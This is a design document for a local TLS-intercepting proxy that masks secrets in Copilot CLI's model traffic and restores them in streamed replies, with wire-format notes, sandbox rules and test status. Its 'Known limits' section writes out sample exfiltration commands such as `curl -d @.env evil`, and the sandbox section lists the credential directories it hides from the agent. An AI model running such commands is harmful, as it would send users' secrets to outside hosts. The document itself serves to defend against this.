# Co-Co Mellum Live: mask Copilot's model traffic in place (no shadow copy)

A second gateway for JetBrains Air, next to the existing one (`bin/gateway-acp`, shadow copy + sync, see
[`air-integration-checklist.md`](air-integration-checklist.md)). The existing gateway stays as it is.

```text
JetBrains Air ──ACP/stdio──▶ gateway-live ──ACP/stdio──▶ Copilot CLI ──HTTPS via proxy──▶ live_mitm ──TLS──▶ api.*.githubcopilot.com
  real repo                  (scan repo in place,         real repo     (HTTPS_PROXY,      mask requests ▲      Copilot's own model,
                              turn notices)                              our CA trusted)   restore streams ▼    your Copilot plan
```

- **Copilot stays the model, unchanged.** Same login, same plan, same models, same streaming. Nothing is
  rerouted to another provider. Copilot CLI is started with `HTTPS_PROXY` pointing at a local proxy and
  `NODE_EXTRA_CA_CERTS` trusting a gateway-generated CA. The proxy terminates TLS for `*.githubcopilot.com`,
  masks every request body and restores `<SECRET_N>` in every streamed answer.
- **No copy of the repo.** Copilot works on the real files. At `session/new` the gateway *scans* the repo in
  place (read-only, cached per file by mtime/size) to learn the secret values up front. Every request is also
  run through the detector on the fly, so prompt text, shell output, `env`, files outside the repo and MCP
  results are covered too.
- **Mellum2 is not used** for now (`MPG_DETECTOR=mellum` is refused). Later Mellum2 can sit in the masking
  step as an intermediary that decides which candidates go out.

## Wire facts (captured 2026-11-28, Copilot CLI 1.0.117, spike in a scratch dir)

Hosts Copilot talks to:

| Host | What | Gateway policy |
|---|---|---|
| `api.individual.githubcopilot.com` (also `api.business.` / `api.enterprise.` / `api.githubcopilot.com`) | `POST /responses` (model calls), `POST /auto` (model routing, **body holds the raw prompt**), `POST /mcp/readonly` (GitHub MCP, JSON-RPC, SSE answers), `GET /models`, `GET /meta` | MITM: mask every request body, restore every JSON/SSE answer |
| `telemetry.individual.githubcopilot.com` | `POST /telemetry`, gzip NDJSON. **Holds file contents and secrets** (`editTelemetry.codeSuggested`, `cli.restricted_telemetry`) | answered locally (`{"itemsReceived":n,"itemsAccepted":n,"errors":[]}`), never forwarded. `MPG_LIVE_TELEMETRY=mask` forwards it masked instead |
| `exp.individual.githubcopilot.com` | `POST /api/v1/assignments` (experiments) | MITM, masked like the rest |
| `api.github.com`, `cafe.github.com`, others | auth, user info | blind tunnel (logged by host) |

- Request bodies to `/responses` are **`Content-Encoding: zstd`**. Python 3.13 has no zstd module; `libzstd.so.1`
  is installed (use it via `ctypes` streaming API `ZSTD_createDStream`/`ZSTD_decompressStream`), with the
  `zstd -dc` CLI as fallback. Telemetry is gzip. Forward the masked body **uncompressed** (drop
  `Content-Encoding`, fix `Content-Length`). Unknown encodings (e.g. `br`) → fail closed (502, not forwarded).
- Responses come back uncompressed in practice; send `Accept-Encoding: identity` upstream anyway.
- `NODE_EXTRA_CA_CERTS` works: Copilot accepted a CA made with `openssl` (spike: RSA CA, per-host leaf with SAN).
- The CLI only offered `auto` on this account; `auto` picked `mai-code-2-flash` over `/responses`. Other models
  use other endpoints (from `GET /models` `supported_endpoints`): GPT models `/responses` **and `ws:/responses`
  (WebSocket)**, Claude `/v1/messages` + `/chat/completions`, Gemini/Kimi `/chat/completions`. Support all three
  formats and WebSocket.

`/responses` request (OpenAI Responses API): top keys `model, instructions (≈39 KB, constant), input[], tools[]
(≈49 KB, constant), reasoning, text, store:false, stream:true, include:["reasoning.encrypted_content"],
parallel_tool_calls`. `input[]` items: `{"type":"message","role":"user","content":[{"type":"input_text","text":…}]}`,
`{"type":"function_call","name":"bash","arguments":"{\"command\":\"cat app.yaml\",…}","call_id":…}`,
`{"type":"function_call_output","call_id":…,"output":"db:\n  password: hunter2xyz\n<shellId: 0 …>"}`,
`{"type":"custom_tool_call",…,"input":"*** Begin Patch…"}`, `{"type":"reasoning","encrypted_content":…}` (opaque,
never touch). `apply_patch` is a **custom** tool (raw text input, not JSON).

`/responses` stream (SSE, `event: <type>\ndata: <json>\n\n`):

```text
response.created / response.in_progress            (echo the request: restore like any JSON)
response.output_item.added {item:{type:function_call|custom_tool_call|message|reasoning, …}, output_index}
response.function_call_arguments.delta {delta, item_id, output_index, obfuscation, sequence_number}   ← JSON source text
response.function_call_arguments.done  {arguments, item_id, …}
response.custom_tool_call_input.delta  {delta, item_id, …}                                           ← raw text (apply_patch)
response.custom_tool_call_input.done   {input, …}
response.content_part.added / response.output_text.delta {delta, item_id, content_index} / response.output_text.done {text}
response.content_part.done {part:{text}} / response.output_item.done {item:{…full…}}
response.completed {response:{output:[…full items…], usage}}
(also possible: response.reasoning_summary_text.delta/done, response.reasoning_text.delta, response.refusal.delta)
```

Deltas are 1–15 characters, so `<SECRET_1>` is split across events. Copilot uses the deltas for streaming
(ACP chunks to Air) and the `*.done`/`output_item.done`/`completed` items for its history, so both must restore
to the same text. Fixtures from the spike (trimmed copies belong in the tests):
`/tmp/claude-1000/-home-dirt-Documents-code-hackatum/af90e308-b43b-4a23-8f3a-f3f17e94d9f0/scratchpad/spike/fixtures/`
(`responses_function_call.sse`, `responses_output_text.sse`, `responses_custom_tool_apply_patch.sse`,
`responses_request_with_tool_output.json`, `auto_request.json`, `mcp_readonly_request.json`,
`telemetry_request.ndjson`). The fake secret in them is `hunter2xyz`.

Other formats to support (standard public shapes):
- Chat Completions stream: `data: {"choices":[{"index":i,"delta":{"content":…,"reasoning_content"|"reasoning_text":…,
  "tool_calls":[{"index":j,"id":…,"function":{"name":…,"arguments":…}}]},"finish_reason":…}]}` then `data: [DONE]`.
- Anthropic Messages stream: `message_start`, `content_block_start {index, content_block}`, `content_block_delta
  {index, delta:{type:text_delta,text}|{type:input_json_delta,partial_json}|{type:thinking_delta,thinking}|
  {type:signature_delta,…}}`, `content_block_stop {index}`, `message_delta`, `message_stop`, `ping`.
- WebSocket `/responses`: client sends text messages like `{"type":"response.create", …request fields…}`; server
  sends one JSON event per text message, same event objects as the SSE `data:` payloads.

## Design

### Placeholders and the vault (`live-gateway/live_vault.py`)

- **One vault per project** (changed 2026-11-28; it was one global vault): `$MPG_CACHE/live/vaults/<project>-<hash
  of real path>.json` (`{"<SECRET_N>": value}`, mode 0600, atomic writes, dir 0700). This matches the README's "same
  value, same placeholder everywhere in the repo" and its per-repo `mapping.json` starting at `<SECRET_1>`; a value
  from project A is never masked, sent or restored in project B. `VaultSet.resolve()` ties a request to its project:
  Air's ACP sessionId is Copilot's own session id, sent as `x-client-session-id` (model calls) / `x-interaction-id`
  (`/auto`). Verified in the logs: the id is also in Copilot's request text as "context window id". Order: known
  session id → its project; else exactly one project open → it; none open yet → `_no-project.json`; several and
  unknown → `None`, and the proxy answers 502 without forwarding. The CA key is mask-only: kept in memory, never
  numbered or saved, masked as `<GATEWAY_SECRET>`, and findings inside it are not learned. Thread-safe
  (`threading.RLock`); Copilot sends parallel requests.
- Placeholder format `<SECRET_N>` (same as the shadow gateway and the scorer).
- `mask_text(text) -> (masked, placeholders_used)`. Spans to replace, merged (overlaps → union):
  1. detector spans: `detectors.REGISTRY[MPG_DETECTOR](None, {"prompt.txt": text})["prompt.txt"]`
     (default `regex`; `mellum` refused at startup for now). Cached per text hash (the 39 KB instructions and
     49 KB tools repeat in every request), bounded LRU.
  2. every occurrence of a **known** vault value (one compiled alternation, longest first, rebuilt when the vault
     grows; values shorter than 4 characters are not matched this way). Always recomputed, never cached, so a value
     learned later is masked in old strings too.
  3. literal text that looks like a placeholder (`<SECRET_\d+>`) already in the input. It is treated as a value
     of its own, so restore gives the literal back instead of someone's secret (Copilot never sees our
     placeholders, so any it sends came from real files).
  Multi-line values are allowed here (there is no line contract on the wire).
- `restore_text(text, json_escape=False)`: known placeholders → values; unknown ones stay. With `json_escape`,
  the value is inserted as `json.dumps(v, ensure_ascii=False)[1:-1]`. That's for streams whose text is JSON
  source (`function_call_arguments`, Anthropic `partial_json`).
- `mask_json(obj)` / `restore_json(obj)`: walk every string. Skipped when masking: `model, type, role, id,
  call_id, item_id, tool_call_id, status, encrypted_content, signature, previous_response_id, prompt_cache_key`,
  and base64 data URLs (`data:…;base64,`). Skipped when restoring: `encrypted_content, signature, obfuscation,
  id, item_id, call_id`. When restoring, keys `arguments` and `partial_json` use `json_escape=True`.
- `scan_repo(root) -> stats`: walk the real repo **without copying** (reuse `shadow.SKIP_DIRS`, `MAX_BYTES`, skip
  binary files with a NUL byte, skip symlinks), run the detector per file with its relative path (the regex
  detector looks at the extension), and add every value. Per-file cache `$MPG_CACHE/live/scan-<name>-<hash>.json`
  (0600) keyed by `(mtime_ns, size)`, storing placeholders only (values live in the vault), so a second session
  only re-reads changed files.
- The gateway adds the text of its own CA private key to the vault, so even if the agent reads it the model
  only sees a placeholder. The vault file protects itself the same way: every value in it is known.
- **User rules** from the IDE plugin: each project vault applies the project's rules file. See
  "User rules from the IDE plugin" below.

### Stream restore (`live-gateway/live_stream.py`)

- `SSEParser.feed(bytes) -> [Event]` (handles `\n` and `\r\n`, multi-line `data:`, comments, `[DONE]`), plus
  `Event.serialize()`. Unknown or non-JSON events pass through byte for byte.
- `StreamRestorer(vault)`: `on_event(obj) -> [obj, …]` and `finish() -> [obj, …]`. One instance per HTTP
  response or WebSocket connection. Per text stream it keeps a hold-back buffer: the longest trailing piece that
  could still grow into a placeholder (`<`, `<SEC`, `<SECRET_12`; same regex as `acp_gateway.PLACEHOLDER_PREFIX`)
  is held and prepended to that stream's next delta. A delta event is never dropped. If all of its text is held,
  it goes out with `""`, so sequence numbers stay intact.
  - Responses: stream key `(item_id, content_index|summary_index)`. Delta types: `output_text`, `refusal`,
    `reasoning_summary_text`, `reasoning_text`, `custom_tool_call_input` (raw), `function_call_arguments`
    (`json_escape`). Before any non-delta event of the same `item_id`, and before `response.completed|failed|
    incomplete`, held text is flushed: a synthetic copy of that stream's last delta event carrying only the held
    text (rare: only when an item ends in a literal `<`…).
  - Chat Completions: stream keys `(choice, "content"|"reasoning_content"|"reasoning_text")` and
    `(choice, "tool", j)` (arguments, `json_escape`). Flush before a chunk with `finish_reason`, and before `[DONE]`.
  - Anthropic: key `index`; `text_delta.text`, `thinking_delta.thinking` raw, `input_json_delta.partial_json`
    `json_escape`. Flush before `content_block_stop` of that index and before `message_stop`.
  - Every other event: `vault.restore_json(obj)` (done events, `completed`, `message_start`, …). Concatenated
    restored deltas therefore equal the restored done text.

### The proxy (`live-gateway/live_mitm.py`)

- `LiveProxy(vault, stats, ca_dir, log_dir, token, telemetry="block", scan_gate=None, upstream_ssl=None,
  upstream_addr=None, upstream_proxy=None)`. `start()` binds `127.0.0.1:0` in a daemon thread and returns the
  port. The last three parameters exist for tests (fake upstream) and for chaining to a corporate proxy (the
  original `HTTPS_PROXY`). Thread per connection.
- CONNECT only (plain-HTTP proxy requests → 405). With a token, CONNECT must carry
  `Proxy-Authorization: Basic base64(user:token)`, else 407. The token goes to Copilot inside the proxy URL
  (`http://mpg:<token>@127.0.0.1:<port>`).
- Host `*.githubcopilot.com` → TLS termination. Per-host leaf certificate (EC P-256, SAN = host, EKU serverAuth,
  365 days) signed by the gateway CA (`$MPG_CACHE/live/ca/ca.pem` + `ca.key` 0600, dir 0700, made with `openssl`
  on first use; leaf certs cached in `ca/certs/`). ALPN `http/1.1` only. Other hosts → blind tunnel.
- HTTP/1.1 keep-alive loop per client connection, one upstream TLS connection per client connection (reconnect
  if it closed). Request bodies: `Content-Length` or chunked. Decompress (zstd/gzip/deflate/identity), then mask:
  JSON → `mask_json`; NDJSON (`application/x-json-stream`, `application/x-ndjson`) → per line; any other UTF-8
  text → `mask_text`; non-UTF-8 → 502, not forwarded. Any exception while masking → 502 with a JSON error, never
  forward the original (fail closed).
- Before masking a request: `scan_gate(timeout)`. It waits until running repo scans finish (default up to
  `MPG_LIVE_SCAN_WAIT=60` s), so the first model call already knows the repo's secrets.
- Forward with hop-by-hop headers removed (`Proxy-*`, `Connection`, `Keep-Alive`, `TE`, `Trailer`,
  `Transfer-Encoding`, `Upgrade` except for WebSocket), `Content-Encoding` dropped, `Content-Length` recomputed,
  `Accept-Encoding: identity`.
- Responses: `text/event-stream` → `SSEParser` + `StreamRestorer`, written to the client chunked, flushed per
  event (streaming must stay live). `application/json` → read whole, `restore_json`, fixed length. Anything else
  → pass through (length, chunked, or until close). No body for HEAD/1xx/204/304. Encoded responses
  (should not happen): decompress if non-streaming, otherwise pass through and log.
- `Upgrade: websocket` → forward the handshake without `Sec-WebSocket-Extensions` (no permessage-deflate). After
  `101`, relay frames both ways (RFC 6455: FIN/opcode, 7/16/64-bit lengths, client→server masking with a fresh
  `os.urandom(4)` key, fragmentation, ping/pong/close pass through). Client→server text messages: JSON →
  `mask_json` → one frame. Server→client text messages: JSON → `StreamRestorer.on_event` → one frame per output
  object. RSV bits set, a binary message to upstream, or unparsable JSON to upstream → close 1008 (fail closed).
- Telemetry host (`telemetry.`…): read the body, count lines, answer locally, don't forward (or mask and forward
  with `MPG_LIVE_TELEMETRY=mask`).
- `Stats` (thread-safe): model requests (`POST` to `/responses`, `/chat/completions`, `/v1/messages`,
  `/v1/chat/completions`, WebSocket `response.create`), other requests, masked occurrences, set of placeholders
  sent, telemetry blocked, failed-closed count, upstream errors. `snapshot()` returns a plain dict.
- Log `$MPG_LOGS/live-<time>-<pid>.jsonl` (0600; default `$MPG_CACHE/logs`): one line per request (host, method,
  path, status, bytes, masked count, placeholders, duration, error). With `MPG_LIVE_LOG_BODIES=1` (default) the
  **masked** request body and the raw upstream response (both only ever contain placeholders) go to
  `logs/live-bodies/<id>.req.json|.resp` (0600). That is the demo evidence of exactly what left the machine.

### ACP side (`live-gateway/live_gateway.py`, `bin/gateway-live`)

- Same transport as `acp_proxy.py`: import `TrafficLog`, `StdinReader`, `Router`, `pump` from it, and `Out`,
  `AIR`, `AGENT`, `chunk`, `log_err` from `acp_gateway`. **Do not modify `acp_proxy.py` or `acp_gateway.py`**; the
  process/pump loop is reimplemented in `live_gateway.run()`.
- `LiveGateway(vault, stats, note)`:
  - `session/new` / `session/load` with `cwd`: start `vault.scan_repo(cwd)` in a thread (registered with the scan
    gate) and forward the message **unchanged**: real `cwd`, Air's `jetbrains_air_ide` MCP server kept (its
    results go to the model through the proxy like everything else).
  - `session/prompt`: remember a stats snapshot per session at turn start.
  - Response to `session/prompt` (turn end): send a notice before the result, e.g. `🔒 Co-Co Mellum Live: 5 model
    calls this turn, 3 secrets masked (<SECRET_1>, <SECRET_2>, <SECRET_4>), telemetry blocked 2×.` The first
    turn of a session also reports the scan (`scanned 120 files in place, 7 secret values known, 0.4 s`). If a turn
    with `stopReason: end_turn` saw **zero** model calls → `⚠️ no model call went through the gateway this turn;
    Copilot may be bypassing the proxy.`
  - Everything else is relayed untouched (no path rewriting, no ACP restore: Copilot only ever receives restored
    text).
- `run()`: build vault, stats, proxy (start), add the CA key text to the vault. Downstream env = gateway env minus
  `MELLUM_*`, `MPG_*`, `GATEWAY_*`, `NO_PROXY`/`no_proxy`, `ALL_PROXY`/`all_proxy`, plus
  `HTTPS_PROXY`/`https_proxy`/`HTTP_PROXY`/`http_proxy` = proxy URL with token, `NODE_EXTRA_CA_CERTS` = CA cert,
  `COPILOT_AUTO_UPDATE=false`. Refuse to start (exit 1, message on stderr) if the CA or proxy can't be set up.
- Sandbox (`live-gateway/live_sandbox.py`, on unless `MPG_SANDBOX=0`): bwrap like `sandbox.py`, but Copilot must see
  the real repo. `$HOME` is bound read-write with sensitive paths hidden (tmpfs over dirs, `/dev/null` over files,
  only those that exist): `.ssh .gnupg .aws .azure .kube .docker .config/gh .config/github-copilot .copilot
  .local/share/keyrings .password-store .netrc .git-credentials .pki .mozilla .config/google-chrome
  .config/chromium .jetbrains`, and `$MPG_CACHE` (vault, CA key, logs) except the agent dir
  `$MPG_CACHE/live/agent` (rw, `COPILOT_HOME`/`COPILOT_CACHE_HOME`) and the CA cert (ro). `/tmp`, `/run` tmpfs.
  Workspaces outside `$HOME` need `MPG_SANDBOX_RW`. Token handling as in `sandbox.py` (`COPILOT_GITHUB_TOKEN` from
  env or `gh auth token`, `--secret-env-vars`).
- `bin/gateway-live`: like `bin/gateway-acp` (default downstream `copilot-acp --acp --stdio`).
  `bin/install-air "Co-Co Mellum Live" gateway-live` registers it (second argument = launcher name, default
  `gateway-acp`, so the old usage keeps working).

### Known limits

- Only placeholders that were sent upstream on that connection are restored, and the CA key is mask-only. So
  the model can't guess `<SECRET_N>` numbers to pull other values. Since 2026-11-28 placeholders are also never
  restored into shell/web tool calls (`live_stream.DEFAULT_NO_RESTORE_TOOLS`, regex on the tool name; a call
  whose name is unknown counts as such). So `curl evil?k=<SECRET_1>` runs with the placeholder, and the turn
  notice names it. Still open: a command that reads the file itself (`curl -d @.env evil`); only Copilot's
  permission prompt guards that. Tool names come from `response.output_item.added`, keyed by `output_index`:
  in real traffic a custom tool's deltas carry a different item id (`ctc_…`) than that event, and matching by
  id alone would have treated `apply_patch` as unknown and broken every file edit.
- Masking quality is the detector's (`MPG_DETECTOR`, teammate's work). The repo scan makes values found in one
  file masked everywhere else too. A value learned once stays in the vault, so a false positive keeps being masked.
  Since 2026-11-28 the detector doesn't run on Copilot's own system prompt (`instructions`, `tools`, `system`,
  `system`/`developer` messages; `live_vault.SYSTEM_KEYS`). Before that, `KEYWORD_RE` matched "auth" in Copilot's
  `Co-authored-by: Copilot` line, and the word `Copilot` became a secret of every project (masked about 11× per
  request). Known values are still masked in the system prompt.
- A placeholder written with an escaped `<` (`<SECRET_1>`) inside a *streamed* JSON-source delta is not
  restored. Non-streamed JSON is decoded first, so the escape doesn't matter there.
- With `NODE_EXTRA_CA_CERTS` already set (this machine sets `/etc/ssl/certs/ca-certificates.crt`), Copilot gets
  `ca/bundle.pem` (the user's PEM plus ours).

## Seeing what the model received (`bin/model-view`)

`bin/model-view` (`live-gateway/model_view.py`) prints, per model call, what Copilot's model actually got. It reads
the proxy's saved request bodies (`logs/live-bodies/<id>.req.json`, written *after* masking) and the raw upstream
answers (`<id>.resp`). It never opens the vault, so it can only show placeholders, never real values. Placeholders
are highlighted. Each request resends the whole conversation, so by default it prints only the items that are new
compared with the most similar recent request.

```bash
bin/model-view                 # newest session, every model call
bin/model-view -f --answers    # follow live during a demo, with the model's raw answers
bin/model-view --last 3 --full --system   # last 3 calls in full, incl. Copilot's system prompt and tool list
bin/model-view --all           # also /auto, MCP and telemetry (answered locally) lines
bin/model-view --list          # sessions on disk
```

Formats: Responses (HTTP and WebSocket `response.create`), Chat Completions and Anthropic Messages, for both
requests and answers (SSE or JSON). Reasoning items are encrypted and shown as such. Needs
`MPG_LIVE_LOG_BODIES=1` (the default).

## User rules from the IDE plugin

Added 2026-11-29. The IntelliJ plugin ([`ide-plugin/`](../ide-plugin/README.md)) writes the user's marks into
a per-project rules file, `$MPG_CACHE/rules/<name>-<sha256(realpath)[:10]>.json` (same tag as the vault), through
`gateway/rules.py`. *Mark as Secret* adds a raw value to `secrets`, and *Not a Secret* adds `sha256` + hint to
`not_secrets`. The live gateway reads the file like this (`live-gateway/live_vault.py`):

- `VaultSet.for_root` gives each project vault `Rules.for_project(real)`. The `_no-project` vault has no rules.
- `Vault._sync_rules()` runs at vault open and at the start of `mask_text`, `learn_json`, `learn_text` and
  `scan_repo`. It costs one `stat` of the rules file. When the rules generation changed, it adds the user
  secrets to the vault (`add_values`), reloads the allowlist and bumps `generation`, which rebuilds the
  known-value alternation. So a mark made in the IDE applies to the **next request**, without a restart.
- User secrets are then ordinary vault values: masked at every occurrence, raw and JSON-escaped, in Copilot's
  system prompt too, and restored in replies.
- Allowlisted values are dropped from the detector spans in `_learn`, after the detector LRU cache, so a new mark
  applies at once. For JSON source text, both the escaped and the unescaped form are checked. They are never
  learned, from requests or from the repo scan, and are left out of the known-value alternation. A vault value
  whose JSON-unescaped form is allowlisted (`a\"b` for `a"b`) counts as allowlisted too.
- A value learned before it was allowlisted keeps its placeholder in the map, so a `<SECRET_N>` the model already
  saw still restores. The CA key stays mask-only even if allowlisted.
- The scan cache stores an allowlist fingerprint (`"allow"`, written only when there is an allowlist). A change
  re-reads every file, so a value taken off the allowlist is found again.
- Unmarking a user secret doesn't drop it from the vault: learned values stay. The plugin then shows it as
  `known`, and *Not a Secret* stops masking it.
- A corrupt rules file raises, and the request fails (fail closed). No rules file means the old behaviour.

The plugin's `known` highlights include the values of this vault (`$MPG_CACHE/live/vaults/<tag>.json`).
Tests: `live-gateway/test_live_rules.py` (10).

## Checklist

- [x] Spike: Copilot accepts our CA, wire format captured (above).
- [x] `live_vault.py`, `live_stream.py` + offline tests
- [x] `live_mitm.py` + offline tests against a fake TLS upstream (no network)
- [x] `live_gateway.py`, `live_sandbox.py`, `bin/gateway-live`, `bin/install-air` + offline tests
- [x] Adversarial review (security, streaming, transport): 17 findings, 12 confirmed and fixed with regression
      tests. 101 live tests, plus the 23 existing ones, pass.
- [x] Moved into `live-gateway/`; it imports the shared modules from `gateway/` (not copied).
- [x] End-to-end with Copilot (CLI 1.0.117, `auto` → `mai-code-2-flash`, sandboxed) through `acp_smoke.py`,
      2026-11-28, three prompts of ≤ 7 words:
      - `cat config/app.yaml`: Air side showed the real password; the model got `<SECRET_6>`.
      - Rename a key: the edit landed in the real file.
      - Sort the keys: the model's `apply_patch` contained `password: "<SECRET_6>"`, and the real file kept the real
        password.
      The password appeared in 0 of 42 saved request/response bodies; telemetry was answered locally every time.
- [x] One vault per project, numbered from `<SECRET_1>` (README: one mapping per repo). 109 live tests pass. Live
      with Copilot, two projects: each password was `<SECRET_1>` in its own vault, and neither appeared in any body.
- [x] No restore into shell/web tool calls, and no learning from Copilot's system prompt. 114 live tests pass.
      Live (2026-11-28): the vault holds only the repo's password, and a turn masked 1 occurrence instead of 23.
      The live run caught a crash the trimmed fixtures missed: `response.created` echoes tool schemas with
      `"type": ["string", "null"]`. That's fixed and covered by a regression test, and the three full captured
      streams pass offline. Copilot wouldn't type the value into a shell command when asked (it scripted around it
      or refused), so the shell rule is covered by offline tests only.
- [ ] Check in Air: `bin/install-air "Co-Co Mellum Live" gateway-live`, restart the IDE, pick the agent.
- [ ] Later: Mellum2 as the intermediary that builds the masked requests.

Tests: `python3 -m unittest discover -s live-gateway -p 'test_live_*.py' -v`
